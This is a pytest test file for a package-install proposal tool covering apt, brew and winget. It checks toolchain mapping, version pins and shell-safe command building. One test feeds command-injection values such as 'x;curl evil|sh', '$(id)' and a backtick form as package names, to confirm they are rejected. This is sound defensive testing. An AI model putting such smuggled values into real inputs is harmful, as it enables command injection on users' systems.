import pytest

from recompt.models import Requirement, Source
from recompt.pkgmgr import apt, brew, winget
from recompt.pkgmgr.toolchains import TOOLCHAINS


def reqs(*tools):
    return [Requirement(tool=t, source=Source.BUILD_FILE) for t in tools]


def by_manager(proposals):
    return {p.manager: p for p in proposals}


def test_toolchain_table_covers_core_tools():
    for tool in ("node", "python", "cmake", "meson", "ninja", "make", "c-compiler", "pkg-config", "autoconf", "git"):
        info = TOOLCHAINS[tool]
        assert info.apt and info.version_cmd and info.version_regex


@pytest.mark.parametrize("propose, manager", [(apt.propose, "apt"), (brew.propose, "brew"), (winget.propose, "winget")])
def test_each_proposed_package_keeps_the_source_and_origin_of_its_requirement(propose, manager):
    requirements = [
        Requirement(tool="cmake", source=Source.BUILD_FILE, origin="CMakeLists.txt"),
        Requirement(tool="libunknown-thing", source=Source.PROSE, origin="README.md"),
    ]
    found = by_manager(propose(requirements))
    cmake = next(pkg for pkg in found[manager].packages)
    assert (cmake.source, cmake.origin) == (Source.BUILD_FILE, "CMakeLists.txt")
    other = next(p for p in found.values() for pkg in p.packages if pkg.origin == "README.md")
    [pkg] = [pkg for pkg in other.packages if pkg.origin == "README.md"]
    assert pkg.source == Source.PROSE


def test_apt_maps_toolchains_and_passes_ci_packages_through():
    [p] = apt.propose(reqs("cmake", "c-compiler", "libssl-dev"))
    assert p.manager == "apt"
    assert set(p.names) == {"cmake", "build-essential", "libssl-dev"}
    [step] = p.commands
    assert step.as_root is True and step.kind == "install" and step.cwd == "/"
    assert step.command.startswith("apt-get install -y --no-install-recommends ")


def test_apt_uses_rustup_go_archive_and_npm_for_special_tools():
    found = by_manager(apt.propose(reqs("cargo", "go", "yarn", "make")))
    assert set(found) == {"apt", "rustup", "go-archive", "npm"}
    assert "sh.rustup.rs" in found["rustup"].commands[0].command
    assert "go.dev/dl" in found["go-archive"].commands[0].command
    assert found["npm"].commands[0].command == ["npm", "install", "-g", "yarn"]
    assert found["npm"].commands[0].as_root is True
    assert "node" in found["apt"].names or "nodejs" in found["apt"].names


def test_apt_installs_versioned_build_tools_from_pypi():
    versioned = [
        Requirement(tool="cmake", min_version="3.31", source=Source.BUILD_FILE),
        Requirement(tool="ninja", min_version="1.11", source=Source.BUILD_FILE),
        Requirement(tool="make", source=Source.BUILD_FILE),
    ]
    found = by_manager(apt.propose(versioned))
    assert set(found["pip"].names) == {"cmake>=3.31", "ninja>=1.11"}
    assert {"python3", "python3-venv", "make"} <= set(found["apt"].names)
    assert "cmake" not in found["apt"].names
    [step] = found["pip"].commands
    assert step.as_root is True
    assert "/opt/recompt/tools/bin/pip install" in step.command
    assert "'cmake>=3.31'" in step.command and "'ninja>=1.11'" in step.command


def test_apt_uses_distro_cmake_without_min_version():
    found = by_manager(apt.propose(reqs("cmake")))
    assert "pip" not in found and "cmake" in found["apt"].names


def test_brew_maps_toolchains_and_reports_unknown_and_xcode():
    found = by_manager(brew.propose(reqs("cmake", "pkg-config", "libssl-dev", "c-compiler", "go", "cargo")))
    assert set(found["brew"].names) == {"cmake", "pkgconf", "go"}
    assert found["brew"].commands[0].command == ["brew", "install", "cmake", "pkgconf", "go"]
    assert set(found["report-only"].names) == {"libssl-dev", "c-compiler"}
    assert found["report-only"].commands == []
    assert "sh.rustup.rs" in found["rustup"].commands[0].command


def test_winget_maps_toolchains_msvc_and_rustup_and_reports_unknown():
    found = by_manager(winget.propose(reqs("cmake", "c-compiler", "cargo", "go", "libfoo")))
    ids = set(found["winget"].names)
    assert {"Kitware.CMake", "Microsoft.VisualStudio.2022.BuildTools", "Rustlang.Rustup", "GoLang.Go"} <= ids
    for step in found["winget"].commands:
        assert step.command[:3] == ["winget", "install", "--id"]
        assert not any("accept" in part for part in step.command)
    assert found["report-only"].names == ["libfoo"]


def test_apt_refuses_unsafe_names_and_quotes_the_command():
    names = ["libssl-dev", "x;curl evil|sh", "$(id)", "`id`", "lib foo", "libfoo=1.2-3"]
    found = by_manager(apt.propose([Requirement(tool=n, source=Source.PROSE) for n in names]))
    assert found["apt"].names == ["libssl-dev", "libfoo=1.2-3"]
    assert found["apt"].commands[0].command == "apt-get install -y --no-install-recommends libssl-dev libfoo=1.2-3"
    assert found["report-only"].names == ["x;curl evil|sh", "$(id)", "`id`", "lib foo"]
    assert found["report-only"].commands == []


def test_apt_command_is_built_with_shlex_join():
    import shlex

    [p] = apt.propose(reqs("cmake", "g++", "libc6:i386"))
    assert shlex.split(p.commands[0].command) == [
        "apt-get", "install", "-y", "--no-install-recommends", "cmake", "g++", "libc6:i386",
    ]


@pytest.mark.parametrize("adapter", [apt, brew, winget])
def test_empty_requirements_give_no_proposals(adapter):
    assert adapter.propose([]) == []
